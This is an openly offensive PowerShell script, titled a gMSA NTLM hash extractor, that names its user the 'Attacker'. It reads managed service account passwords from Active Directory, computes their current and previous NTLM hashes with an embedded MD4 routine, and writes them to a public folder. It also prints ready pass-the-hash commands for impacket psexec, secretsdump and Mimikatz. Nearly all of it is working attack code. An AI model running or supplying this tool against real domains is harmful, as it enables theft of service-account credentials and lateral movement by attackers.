# gMSA NTLM Hash Extractor
# Reads msDS-ManagedPassword and computes the NTLM hash
# Pure PowerShell + inline C# for MD4 (no external tools)
# Output: screen + C:\Users\Public\gmsa-out.txt

param(
    [string]$targetAccount = ""
)

$outfile = "C:\Users\Public\gmsa-out.txt"
$o = ""
function w($s) { $global:o += $s + "`r`n"; Write-Host $s }

w "============================================"
w " gMSA NTLM HASH EXTRACTOR - $(Get-Date)"
w " Attacker: $env:USERDOMAIN\$env:USERNAME"
w "============================================"
w ""

# --- MD4 Implementation via Add-Type ---
# NTLM = MD4(password_bytes) and .NET doesn't have MD4 built in
# So we bring our own

$md4Source = @"
using System;
using System.Text;

public class MD4Hash
{
    // MD4 implementation for NTLM hash computation
    static uint F(uint x, uint y, uint z) { return (x & y) | (~x & z); }
    static uint G(uint x, uint y, uint z) { return (x & y) | (x & z) | (y & z); }
    static uint H(uint x, uint y, uint z) { return x ^ y ^ z; }
    static uint RL(uint x, int n) { return (x << n) | (x >> (32 - n)); }

    public static byte[] Compute(byte[] input)
    {
        // Pre-processing: padding
        int origLen = input.Length;
        int padLen = 64 - ((origLen + 9) % 64);
        if (padLen == 64) padLen = 0;
        byte[] msg = new byte[origLen + 1 + padLen + 8];
        Array.Copy(input, msg, origLen);
        msg[origLen] = 0x80;
        long bitLen = (long)origLen * 8;
        for (int i = 0; i < 8; i++)
            msg[msg.Length - 8 + i] = (byte)(bitLen >> (i * 8));

        // Initialize
        uint a = 0x67452301, b = 0xefcdab89, c = 0x98badcfe, d = 0x10325476;

        // Process each 64-byte block
        for (int offset = 0; offset < msg.Length; offset += 64)
        {
            uint[] X = new uint[16];
            for (int i = 0; i < 16; i++)
                X[i] = BitConverter.ToUInt32(msg, offset + i * 4);

            uint aa = a, bb = b, cc = c, dd = d;

            // Round 1
            a = RL(a + F(b,c,d) + X[ 0],  3); d = RL(d + F(a,b,c) + X[ 1],  7);
            c = RL(c + F(d,a,b) + X[ 2], 11); b = RL(b + F(c,d,a) + X[ 3], 19);
            a = RL(a + F(b,c,d) + X[ 4],  3); d = RL(d + F(a,b,c) + X[ 5],  7);
            c = RL(c + F(d,a,b) + X[ 6], 11); b = RL(b + F(c,d,a) + X[ 7], 19);
            a = RL(a + F(b,c,d) + X[ 8],  3); d = RL(d + F(a,b,c) + X[ 9],  7);
            c = RL(c + F(d,a,b) + X[10], 11); b = RL(b + F(c,d,a) + X[11], 19);
            a = RL(a + F(b,c,d) + X[12],  3); d = RL(d + F(a,b,c) + X[13],  7);
            c = RL(c + F(d,a,b) + X[14], 11); b = RL(b + F(c,d,a) + X[15], 19);

            // Round 2
            uint k2 = 0x5A827999;
            a = RL(a + G(b,c,d) + X[ 0] + k2,  3); d = RL(d + G(a,b,c) + X[ 4] + k2,  5);
            c = RL(c + G(d,a,b) + X[ 8] + k2,  9); b = RL(b + G(c,d,a) + X[12] + k2, 13);
            a = RL(a + G(b,c,d) + X[ 1] + k2,  3); d = RL(d + G(a,b,c) + X[ 5] + k2,  5);
            c = RL(c + G(d,a,b) + X[ 9] + k2,  9); b = RL(b + G(c,d,a) + X[13] + k2, 13);
            a = RL(a + G(b,c,d) + X[ 2] + k2,  3); d = RL(d + G(a,b,c) + X[ 6] + k2,  5);
            c = RL(c + G(d,a,b) + X[10] + k2,  9); b = RL(b + G(c,d,a) + X[14] + k2, 13);
            a = RL(a + G(b,c,d) + X[ 3] + k2,  3); d = RL(d + G(a,b,c) + X[ 7] + k2,  5);
            c = RL(c + G(d,a,b) + X[11] + k2,  9); b = RL(b + G(c,d,a) + X[15] + k2, 13);

            // Round 3
            uint k3 = 0x6ED9EBA1;
            a = RL(a + H(b,c,d) + X[ 0] + k3,  3); d = RL(d + H(a,b,c) + X[ 8] + k3,  9);
            c = RL(c + H(d,a,b) + X[ 4] + k3, 11); b = RL(b + H(c,d,a) + X[12] + k3, 15);
            a = RL(a + H(b,c,d) + X[ 2] + k3,  3); d = RL(d + H(a,b,c) + X[10] + k3,  9);
            c = RL(c + H(d,a,b) + X[ 6] + k3, 11); b = RL(b + H(c,d,a) + X[14] + k3, 15);
            a = RL(a + H(b,c,d) + X[ 1] + k3,  3); d = RL(d + H(a,b,c) + X[ 9] + k3,  9);
            c = RL(c + H(d,a,b) + X[ 5] + k3, 11); b = RL(b + H(c,d,a) + X[13] + k3, 15);
            a = RL(a + H(b,c,d) + X[ 3] + k3,  3); d = RL(d + H(a,b,c) + X[11] + k3,  9);
            c = RL(c + H(d,a,b) + X[ 7] + k3, 11); b = RL(b + H(c,d,a) + X[15] + k3, 15);

            a += aa; b += bb; c += cc; d += dd;
        }

        byte[] hash = new byte[16];
        Array.Copy(BitConverter.GetBytes(a), 0, hash, 0, 4);
        Array.Copy(BitConverter.GetBytes(b), 0, hash, 4, 4);
        Array.Copy(BitConverter.GetBytes(c), 0, hash, 8, 4);
        Array.Copy(BitConverter.GetBytes(d), 0, hash, 12, 4);
        return hash;
    }

    public static string ComputeHex(byte[] input)
    {
        byte[] hash = Compute(input);
        return BitConverter.ToString(hash).Replace("-", "").ToLower();
    }
}
"@

try {
    Add-Type -TypeDefinition $md4Source -ErrorAction SilentlyContinue
    w "[+] MD4 hash engine loaded"
} catch {
    if ($_.Exception.Message -match "already exists") {
        w "[+] MD4 hash engine already loaded"
    } else {
        w "[!] Failed to load MD4 engine: $($_.Exception.Message)"
        $o | Out-File -FilePath $outfile -Encoding UTF8
        return
    }
}
w ""

# --- Find gMSA accounts ---
$rootDSE = [ADSI]"LDAP://RootDSE"
$defaultNC = $rootDSE.defaultNamingContext

$gmsaSearcher = New-Object DirectoryServices.DirectorySearcher
$gmsaSearcher.SearchRoot = [ADSI]"LDAP://$defaultNC"
$gmsaSearcher.Filter = "(objectClass=msDS-GroupManagedServiceAccount)"
$gmsaSearcher.PageSize = 1000
$gmsaSearcher.PropertiesToLoad.AddRange(@(
    "samaccountname",
    "msDS-ManagedPassword",
    "serviceprincipalname",
    "memberof",
    "distinguishedname"
))
$gmsaResults = $gmsaSearcher.FindAll()

if ($gmsaResults.Count -eq 0) {
    w "[!] No gMSA accounts found"
    $o | Out-File -FilePath $outfile -Encoding UTF8
    return
}

w "[*] Found $($gmsaResults.Count) gMSA account(s)"
w ""

foreach ($gmsa in $gmsaResults) {
    $acctName = [string]$gmsa.Properties["samaccountname"]
    $spns     = @($gmsa.Properties["serviceprincipalname"])
    $groups   = @($gmsa.Properties["memberof"])
    $blob     = $gmsa.Properties["msds-managedpassword"]

    # If targeting a specific account, skip others
    if (![string]::IsNullOrEmpty($targetAccount) -and $acctName -ne $targetAccount) { continue }

    w "============================================"
    w " Account: $acctName"
    w "============================================"
    if ($spns)   { w " SPNs    : $($spns -join ', ')" }
    if ($groups) { w " MemberOf: $($groups -join "`r`n           ")" }
    w ""

    if (!$blob -or $blob.Count -eq 0) {
        w " [FAIL] Cannot read msDS-ManagedPassword (access denied)"
        w ""
        continue
    }

    # --- Parse the MSDS-MANAGEDPASSWORD_BLOB ---
    # Structure:
    #   USHORT Version              (offset 0)
    #   USHORT Reserved             (offset 2)
    #   ULONG  Length               (offset 4)
    #   USHORT CurrentPwdOffset     (offset 8)
    #   USHORT PreviousPwdOffset    (offset 10) - 0 if none
    #   USHORT QueryPwdIntervalOff  (offset 12)
    #   USHORT UnchangedPwdIntOff   (offset 14)
    # Current password starts at CurrentPwdOffset, is UTF-16LE bytes
    # Password length = (next_offset - current_offset) or calculated from blob

    $blobBytes = [byte[]]$blob[0]
    w " [+] Blob size: $($blobBytes.Length) bytes"

    $version        = [BitConverter]::ToUInt16($blobBytes, 0)
    $length         = [BitConverter]::ToUInt32($blobBytes, 4)
    $currPwdOffset  = [BitConverter]::ToUInt16($blobBytes, 8)
    $prevPwdOffset  = [BitConverter]::ToUInt16($blobBytes, 10)
    $queryIntOffset = [BitConverter]::ToUInt16($blobBytes, 12)
    $unchgIntOffset = [BitConverter]::ToUInt16($blobBytes, 14)

    w " [+] Version: $version | CurrentPwdOffset: $currPwdOffset | PrevPwdOffset: $prevPwdOffset"

    # Calculate current password length
    # Password ends at the next field offset, or use a fixed 256 bytes (gMSA passwords are 256 bytes)
    $pwdLength = 0
    if ($prevPwdOffset -gt 0 -and $prevPwdOffset -gt $currPwdOffset) {
        $pwdLength = $prevPwdOffset - $currPwdOffset
    } elseif ($queryIntOffset -gt $currPwdOffset) {
        $pwdLength = $queryIntOffset - $currPwdOffset
    } else {
        # Default gMSA password length is 256 bytes (128 UTF-16LE chars)
        $pwdLength = 256
        # But don't exceed blob
        if (($currPwdOffset + $pwdLength) -gt $blobBytes.Length) {
            $pwdLength = $blobBytes.Length - $currPwdOffset
        }
    }

    w " [+] Password blob length: $pwdLength bytes"

    # Extract the raw password bytes
    $pwdBytes = New-Object byte[] $pwdLength
    [Array]::Copy($blobBytes, $currPwdOffset, $pwdBytes, 0, $pwdLength)

    # --- Compute NTLM hash (MD4 of the raw password bytes) ---
    $ntlmHash = [MD4Hash]::ComputeHex($pwdBytes)

    w ""
    w " [+] ============================================"
    w " [+]  NTLM HASH EXTRACTED"
    w " [+] ============================================"
    w " [+]  Account : $acctName"
    w " [+]  NTLM    : $ntlmHash"
    w " [+] ============================================"
    w ""
    w " [*] Usage examples:"
    w "     Pass-the-Hash with impacket:"
    w "       psexec.py -hashes :$ntlmHash $env:USERDOMAIN/$acctName@<target>"
    w "       secretsdump.py -hashes :$ntlmHash $env:USERDOMAIN/$acctName@<DC>"
    w ""
    w "     Pass-the-Hash with Mimikatz:"
    w "       sekurlsa::pth /user:$acctName /domain:$env:USERDOMAIN /ntlm:$ntlmHash"
    w ""

    # Check for previous password too
    if ($prevPwdOffset -gt 0 -and $prevPwdOffset -lt $blobBytes.Length) {
        $prevPwdLength = $queryIntOffset - $prevPwdOffset
        if ($prevPwdLength -gt 0 -and ($prevPwdOffset + $prevPwdLength) -le $blobBytes.Length) {
            $prevPwdBytes = New-Object byte[] $prevPwdLength
            [Array]::Copy($blobBytes, $prevPwdOffset, $prevPwdBytes, 0, $prevPwdLength)
            $prevHash = [MD4Hash]::ComputeHex($prevPwdBytes)
            w " [+] Previous NTLM hash: $prevHash"
            w "     (May still work if password was recently rotated)"
            w ""
        }
    }
}

w "============================================"
w " DONE - $(Get-Date)"
w "============================================"

$o | Out-File -FilePath $outfile -Encoding UTF8
Write-Host "[+] Saved to $outfile"